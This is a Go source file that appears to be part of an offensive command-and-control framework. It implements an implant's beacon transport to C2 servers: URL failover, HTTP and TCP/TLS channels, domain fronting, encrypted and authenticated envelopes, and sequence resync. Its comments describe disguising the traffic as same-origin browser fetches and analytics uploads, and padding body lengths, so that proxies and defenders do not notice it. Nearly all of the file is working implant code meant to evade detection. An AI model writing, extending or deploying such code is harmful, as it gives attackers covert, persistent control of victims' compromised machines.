package main

import (
	"bytes"
	"crypto/hmac"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"log"
	"net"
	"net/http"
	"sort"
	"strconv"
	"strings"
	"sync/atomic"
	"time"

	"github.com/r0si/zshell/pkg/protocol"
)

// maxBeaconResponseBytes bounds a single C2 response. The server caps beacon
// envelopes well below this; the limit exists so a rogue endpoint cannot turn
// the implant into an unbounded buffer.
const maxBeaconResponseBytes = protocol.MaxBeaconFrameSize

// applyBrowserFetchCamouflage gives the beacon request the metadata a
// same-origin fetch() from the site itself carries: a Referer page, an Origin
// on writes, and the Sec-Fetch triple. Without them the request advertises
// "custom client" to any proxy that logs headers, no matter how good the UA
// is. Profile-supplied headers are applied afterwards, so an explicit
// Referer/Origin/Sec-Fetch still wins.
func applyBrowserFetchCamouflage(req *http.Request, domainFront string) {
	if req == nil || req.URL == nil {
		return
	}
	scheme := req.URL.Scheme
	if scheme == "" {
		scheme = "http"
	}
	host := req.URL.Host
	if domainFront != "" {
		host = domainFront
	}
	if host == "" {
		return
	}
	origin := scheme + "://" + host
	if req.Header.Get("Referer") == "" {
		req.Header.Set("Referer", origin+"/")
	}
	// Browsers attach Origin to state-changing requests (POST/PUT/PATCH),
	// not to plain GET/HEAD fetches.
	if req.Method != http.MethodGet && req.Method != http.MethodHead && req.Header.Get("Origin") == "" {
		req.Header.Set("Origin", origin)
	}
	if req.Header.Get("Sec-Fetch-Site") == "" {
		req.Header.Set("Sec-Fetch-Site", "same-origin")
	}
	if req.Header.Get("Sec-Fetch-Mode") == "" {
		req.Header.Set("Sec-Fetch-Mode", "cors")
	}
	if req.Header.Get("Sec-Fetch-Dest") == "" {
		req.Header.Set("Sec-Fetch-Dest", "empty")
	}
}

func writeBeaconFrame(w io.Writer, body []byte) error {
	return protocol.WriteFrame(w, body, maxBeaconResponseBytes)
}

func readBeaconFrame(r io.Reader) ([]byte, error) {
	return protocol.ReadFrame(r, maxBeaconResponseBytes)
}

func readBoundedBeaconResponse(r io.Reader) ([]byte, error) {
	return readBoundedBeaconResponseLimit(r, maxBeaconResponseBytes)
}

func readBoundedBeaconResponseLimit(r io.Reader, limit int) ([]byte, error) {
	if limit <= 0 {
		return nil, fmt.Errorf("invalid beacon response limit %d", limit)
	}
	data, err := io.ReadAll(io.LimitReader(r, int64(limit)+1))
	if err != nil {
		return nil, err
	}
	if len(data) == 0 {
		return nil, fmt.Errorf("empty beacon response")
	}
	if len(data) > limit {
		return nil, fmt.Errorf("beacon response exceeds %d bytes", limit)
	}
	return data, nil
}

// HTTP failure state is shared by the beacon loop. It is intentionally
// best-effort: parallel mode may overwrite it, but the only consumers are the
// register-recovery hint and the backoff floor.
var (
	lastHTTPStatus        atomic.Int32 // 0 = no response, otherwise last HTTP status
	lastHTTPRetryDeadline atomic.Int64 // UnixNano; 0 = none
	lastTransportError    atomic.Value // string; last datagram/transport failure
	// peerCanInflate is learned from the server's authenticated response. Only
	// after that arrives does the agent gzip its own beacon plaintexts.
	peerCanInflate atomic.Bool
)

func noteTransportError(reason string) {
	lastTransportError.Store(reason)
}

func transportErrorSnapshot() string {
	if value := lastTransportError.Load(); value != nil {
		if reason, ok := value.(string); ok {
			return reason
		}
	}
	return ""
}

const maxHTTPRetryAfter = 5 * time.Minute

// parseRetryAfter accepts both forms allowed by RFC 9110: delay-seconds and
// an HTTP-date. Invalid or past values mean "no hint".
func parseRetryAfter(raw string, now time.Time) time.Duration {
	raw = strings.TrimSpace(raw)
	if raw == "" {
		return 0
	}
	if secs, err := strconv.Atoi(raw); err == nil {
		if secs <= 0 {
			return 0
		}
		d := time.Duration(secs) * time.Second
		if d > maxHTTPRetryAfter {
			return maxHTTPRetryAfter
		}
		return d
	}
	if t, err := http.ParseTime(raw); err == nil {
		d := t.Sub(now)
		if d <= 0 {
			return 0
		}
		if d > maxHTTPRetryAfter {
			return maxHTTPRetryAfter
		}
		return d
	}
	return 0
}

func recordHTTPRetryAfter(resp *http.Response, now time.Time) {
	if resp == nil {
		return
	}
	if d := parseRetryAfter(resp.Header.Get("Retry-After"), now); d > 0 {
		lastHTTPRetryDeadline.Store(now.Add(d).UnixNano())
	}
}

// peekHTTPRetryAfter returns the remaining server-requested delay WITHOUT
// clearing it. The backoff loop peeks before sleeping and consumes only once
// the sleep actually elapsed: taking the value up front lost the floor whenever
// the sleep was interrupted (network change, ghost transition), so the next
// attempt could fire before Retry-After expired and turned a 429 into a retry
// storm.
func peekHTTPRetryAfter() time.Duration {
	return remainingRetryAfter(lastHTTPRetryDeadline.Load(), time.Now())
}

// takeHTTPRetryAfter returns and clears the remaining server-requested delay.
func takeHTTPRetryAfter() time.Duration {
	deadline := lastHTTPRetryDeadline.Load()
	if deadline <= 0 {
		return 0
	}
	d := remainingRetryAfter(deadline, time.Now())
	if d <= 0 {
		lastHTTPRetryDeadline.Store(0)
		return 0
	}
	lastHTTPRetryDeadline.Store(0)
	return d
}

// clearHTTPRetryAfter drops the floor once it has been honoured (or expired).
func clearHTTPRetryAfter() {
	lastHTTPRetryDeadline.Store(0)
}

func remainingRetryAfter(deadlineUnixNano int64, now time.Time) time.Duration {
	if deadlineUnixNano <= 0 {
		return 0
	}
	d := time.Until(time.Unix(0, deadlineUnixNano))
	if d <= 0 {
		return 0
	}
	if d > maxHTTPRetryAfter {
		return maxHTTPRetryAfter
	}
	return d
}

// beaconStatusResetsSession limits ECDH invalidation to the one status the
// teamserver uses for a bad/unknown frame (400). A 429 or 5xx is transient
// backpressure/server trouble: dropping the session there turned a short
// overload into a handshake storm and threw away the fast path.
func beaconStatusResetsSession(code int) bool {
	return code == http.StatusBadRequest
}

// protocolRejectionShown keeps the protocol notice to one line per implant
// process: the server refuses every beacon, so the implant would otherwise
// print the same reason on every retry.
var protocolRejectionShown atomic.Bool

// noteProtocolRejection reports that the server refused the beacon because
// this implant's protocol version is not served (or because the server is
// behind). The operator sees the reason in the implant's output instead of
// an endless silent retry loop.
func noteProtocolRejection(body io.Reader) {
	if body == nil || protocolRejectionShown.Swap(true) {
		return
	}
	raw, err := io.ReadAll(io.LimitReader(body, 1024))
	if err != nil && len(raw) == 0 {
		return
	}
	reason := strings.TrimSpace(string(raw))
	// The server answers with {"success":false,"error":"..."}; fall back to
	// the raw text when the body is not that shape.
	var payload struct {
		Error string `json:"error"`
	}
	if json.Unmarshal(raw, &payload) == nil && payload.Error != "" {
		reason = payload.Error
	}
	if reason == "" {
		reason = "the server does not serve this implant's protocol version"
	}
	fmt.Printf("[!] Beacon refused: %s\n", reason)
}

// beaconResponseBodyIsJSON rejects a 200 that cannot be the protocol's JSON
// envelope (captive portal HTML, proxy error page, empty body).
func beaconResponseBodyIsJSON(data []byte) bool {
	return len(data) > 0 && json.Valid(data)
}

// c2URLsSnapshot returns a stable snapshot of the C2 URL list. The slice is
// never mutated after being published via c2URLsStore, so callers may iterate
// it without locking. Reading the old C2URLs slice directly (with a separate
// currentC2Idx) allowed an index-out-of-range panic when the list was replaced
// concurrently (e.g. on profile rotate) while another goroutine indexed it.
func c2URLsSnapshot() []string {
	if v := c2URLsAtomic.Load(); v != nil {
		return v.([]string)
	}
	return nil
}

// c2URLsStore publishes a new C2 URL list together with the index of the last
// working server, atomically, so readers can never observe a slice/idx mismatch.
func c2URLsStore(urls []string, idx int32) {
	if len(urls) == 0 {
		idx = 0
	} else if idx < 0 || idx >= int32(len(urls)) {
		idx = 0
	}
	c2URLsAtomic.Store(urls)
	currentC2Idx.Store(idx)
}

// c2URLAtIndex returns the C2 URL at i, clamped to the current list length so a
// stale index hint can never panic.
func c2URLAtIndex(i int) string {
	urls := c2URLsSnapshot()
	if len(urls) == 0 {
		return ""
	}
	if i < 0 || i >= len(urls) {
		i = 0
	}
	return urls[i]
}

func sendToC2(idx int, body []byte) []byte {
	urls := c2URLsSnapshot()
	if idx < 0 || idx >= len(urls) {
		return nil
	}
	url := urls[idx]

	beaconURI := beaconHTTPURI()

	method := getActiveBeaconMethodFromConfig()
	if method == "" {
		method = "POST"
	}
	// Pad the outbound body with length-prefixed random bytes when
	// ContentLengthJitter is enabled; the enclosed envelope is unchanged.
	body = padBeaconBody(body)
	req, err := http.NewRequest(method, url+beaconURI, bytes.NewReader(body))
	if err != nil {
		return nil
	}
	// Analytics-mimic baseline in fixed canonical order so every beacon
	// emits the identical sequence (map iteration order would be a
	// per-beacon fingerprint): opaque bytes as text/plain POSTed to /collect,
	// like an analytics telemetry upload.
	req.Header.Set("Content-Type", "text/plain;charset=UTF-8")
	req.Header.Set("User-Agent", getActiveUserAgentFromConfig())
	req.Header.Set("Accept", "*/*")
	req.Header.Set("Accept-Language", "en-US,en;q=0.9")
	req.Header.Set("Accept-Encoding", "gzip, deflate, br")
	req.Header.Set("Connection", "keep-alive")
	applyBrowserFetchCamouflage(req, DomainFront)
	if activeHeaders := getActiveHeaders(); len(activeHeaders) > 0 {
		keys := make([]string, 0, len(activeHeaders))
		for k := range activeHeaders {
			keys = append(keys, k)
		}
		sort.Strings(keys)
		for _, k := range keys {
			req.Header.Set(k, activeHeaders[k])
		}
	}

	if DomainFront != "" {
		req.Host = DomainFront
	}

	resp, err := client.Do(req)
	if err != nil {
		if Debug {
			fmt.Printf("[!] Beacon to %s failed: %v\n", url, err)
		}
		return nil
	}
	defer resp.Body.Close()

	// Learn the server clock from every response, including the rejection of a
	// frame whose timestamp was outside the server's tolerance. This is what
	// lets a host with a badly skewed clock recover instead of retrying with
	// the same wrong time forever.
	noteServerClock(resp.Header)

	lastHTTPStatus.Store(int32(resp.StatusCode))
	if resp.StatusCode != http.StatusOK {
		if Debug {
			fmt.Printf("[!] %s returned %d\n", url, resp.StatusCode)
		}
		if resp.StatusCode == http.StatusUpgradeRequired {
			// The server refused the beacon because this agent's protocol
			// version is not served (or the server is behind). Say so once:
			// otherwise the implant retries in silence and the operator only
			// sees an agent that never comes online.
			noteProtocolRejection(resp.Body)
		}
		if resp.StatusCode == http.StatusTooManyRequests || resp.StatusCode == http.StatusServiceUnavailable {
			recordHTTPRetryAfter(resp, time.Now())
		}
		// Only a 400 says the frame/session is unusable. 429/5xx mean the
		// endpoint is alive but asking us to slow down or retrying later;
		// invalidating ECDH here caused needless handshakes under load.
		if beaconStatusResetsSession(resp.StatusCode) {
			if ecdhSess != nil {
				ecdhSess.invalidate()
			}
			inFastMode.Store(true)
		}
		return nil
	}

	// Read one byte past the shared cap so an oversized body is rejected rather
	// than silently truncated into a corrupt envelope.
	data, err := readBoundedBeaconResponse(resp.Body)
	if err != nil {
		if Debug {
			fmt.Printf("[!] Beacon response from %s refused: %v\n", url, err)
		}
		return nil
	}
	if Debug {
		fmt.Printf("[+] Beacon OK from %s, response %d bytes\n", url, len(data))
	}
	// A 200 is not automatically a beacon response: captive portals, proxies
	// and misconfigured front ends answer with HTML. Returning that body made
	// the caller clear the failure counter and drop the pending task results.
	if !beaconResponseBodyIsJSON(data) {
		if Debug {
			fmt.Printf("[!] %s returned 200 with a non-JSON body (%d bytes); treating as failure\n", url, len(data))
		}
		return nil
	}
	lastHTTPRetryDeadline.Store(0)
	return data
}

func sendBeacon(body []byte) []byte {
	startIdx := int(currentC2Idx.Load())
	urls := c2URLsSnapshot()
	for i := 0; i < len(urls); i++ {
		idx := (startIdx + i) % len(urls)
		data := sendToC2(idx, body)
		if data != nil {
			currentC2Idx.Store(int32(idx))
			return data
		}
	}
	return nil
}

// sendTCPBeacon implements the TCP transport using length-prefixed JSON framing.
// The C2 URL may be tcp://host:port, tls://host:port, or an http(s) URL whose
// host:port is reused after transport failover — never dial the raw URL. The
// endpoint list is swept in failover order, so a dead primary does not strand
// an agent that has a second tcp:// or tls:// URL configured.
func sendTCPBeacon(body []byte) []byte {
	return forEachC2Endpoint("tcp", func(_ int, raw, hostPort, scheme string) []byte {
		return sendTCPBeaconAt(raw, hostPort, scheme, body)
	})
}

func sendTCPBeaconAt(raw, addr, scheme string, body []byte) []byte {
	var conn net.Conn
	var err error

	useTLS := c2UseTLS(scheme)
	if useTLS {
		conn, err = dialUTLSTCP("tcp", addr)
	} else {
		conn, err = net.DialTimeout("tcp", addr, 10*time.Second)
	}
	if err != nil {
		if Debug {
			fmt.Printf("[!] TCP beacon to %s dial failed: %v\n", raw, err)
		}
		return nil
	}
	defer conn.Close()
	conn.SetDeadline(time.Now().Add(30 * time.Second))

	if err := writeBeaconFrame(conn, body); err != nil {
		return nil
	}
	rbuf, err := readBeaconFrame(conn)
	if err != nil {
		return nil
	}
	return rbuf
}

// tryResync applies a server resync signal: a plaintext, MAC-signed envelope
// carrying the server's current last_seq. If the MAC verifies, the local
// counter is snapped to it so subsequent beacons are accepted instead of being
// permanently rejected as replays.
//
// It moves in BOTH directions. Only fast-forwarding handled the "we are behind"
// desync; when our persisted sequence ran AHEAD (a state file written before a
// send that never reached the server, a restored spool, a server DB rollback)
// every frame was rejected as a future sequence and the agent never recovered,
// because the only correction it accepted was one that raised the number.
// last_seq 0 is left alone: that means the server has no record yet, and
// snapping to 1 could replay sequence numbers it has already seen.
func tryResync(body []byte) {
	var r struct {
		Seq     uint64 `json:"seq"`
		ECDHPub string `json:"ecdh_pub"`
		Mac     string `json:"mac"`
		LastSeq uint64 `json:"last_seq"`
	}
	if err := json.Unmarshal(body, &r); err != nil {
		return
	}
	if r.ECDHPub == "" || r.Mac == "" {
		return
	}
	if !verifyResponseMAC(r.Seq, r.ECDHPub, r.Mac) {
		if Debug {
			log.Printf("[!] resync response MAC mismatch, ignoring")
		}
		return
	}
	seqMu.Lock()
	next := r.LastSeq + 1
	// last_seq 0 means the server has no record of this agent's sequence yet;
	// snapping back to 1 there would replay numbers it may already have seen.
	changed := r.LastSeq > 0 && beaconSeq != next
	if changed {
		beaconSeq = next
	}
	seqMu.Unlock()
	if changed {
		persistBeaconState()
		inFastMode.Store(true)
		if Debug {
			log.Printf("[*] resynced sequence to %d (server last_seq=%d)", next, r.LastSeq)
		}
	}
}

// verifyResponseMAC checks the server's authentication response MAC:
// HMAC(regKey, agentUUID || seq || server_pub). Guards against MITM public-key
// substitution. A missing/invalid registration key fails closed.
func verifyResponseMAC(seq uint64, serverPubB64, macB64 string) bool {
	if agentRegKey == nil || macB64 == "" || serverPubB64 == "" {
		return false
	}
	expected := computeFrameMAC(agentRegKey, agentUUID, strconv.FormatUint(seq, 10), serverPubB64)
	got, err := base64.StdEncoding.DecodeString(macB64)
	if err != nil {
		return false
	}
	return hmac.Equal(expected, got)
}

// buildBeaconEnvelope wraps a plaintext beacon request in the v2 transport
// envelope: registration (first run), authenticated handshake (session
// missing/rekey), or AES-256-GCM ciphertext bound to (uuid, seq). Encryption
// is mandatory — there is no plaintext or legacy XOR fallback.
// Returns the bytes to transmit, the frame kind, the frame sequence and
// ok=false when the payload MUST NOT be sent.
func buildBeaconEnvelope(body []byte) (sendBody []byte, kind agentFrameKind, seq uint64, ok bool) {
	if ecdhSess == nil || identityPriv == nil {
		return nil, 0, 0, false
	}
	seq = nextBeaconSeq()
	// Follow the teamserver's clock when we have learned it (see
	// agent_clock.go): a host more than five minutes off would otherwise have
	// every registration/handshake rejected as stale.
	ts := beaconTimestamp()
	env := v2Envelope{UUID: agentUUID, Seq: seq, TS: ts}

	seqMu.Lock()
	reg := registered
	rekey := rekeyRequested
	seqMu.Unlock()

	switch {
	case !reg:
		// One-time registration binds the identity key.
		kind = agentFrameRegister
		idPub := identityPubB64()
		if idPub == "" || agentRegKey == nil {
			return nil, 0, 0, false
		}
		env.ECDHPub = idPub
		env.IdentityPub = idPub
		env.SecretID = RegSecretIDStr
		env.RegHMAC = base64.StdEncoding.EncodeToString(computeRegHMAC(agentRegKey, agentUUID, idPub, ts, seq))
	case ecdhSess.needsHandshake() || rekey:
		// Authenticated handshake with a fresh ephemeral key.
		kind = agentFrameHandshake
		env.ECDHPub = ecdhSess.publicKeyB64()
		if agentRegKey == nil {
			return nil, 0, 0, false
		}
		// v3: carry the per-implant secret id so the server can authenticate the
		// handshake against the secret store even if the implant row was deleted
		// server-side. This is what lets a v3 agent recover after row deletion.
		env.SecretID = RegSecretIDStr
		env.Mac = base64.StdEncoding.EncodeToString(computeFrameMAC(agentRegKey, agentUUID, env.ECDHPub, strconv.FormatInt(ts, 10), strconv.FormatUint(seq, 10)))
	default:
		kind = agentFrameEncrypted
		aad := []byte(agentUUID + "\x00" + strconv.FormatUint(seq, 10))
		cipherB64, err := ecdhSess.encryptAESGCMWithAAD(body, aad)
		if err != nil {
			return nil, 0, 0, false
		}
		env.CipherB64 = cipherB64
	}

	// Persist the sequence before sending so it can never go backwards.
	persistBeaconState()

	envelopeJSON, err := json.Marshal(env)
	if err != nil {
		return nil, 0, 0, false
	}
	return envelopeJSON, kind, seq, true
}
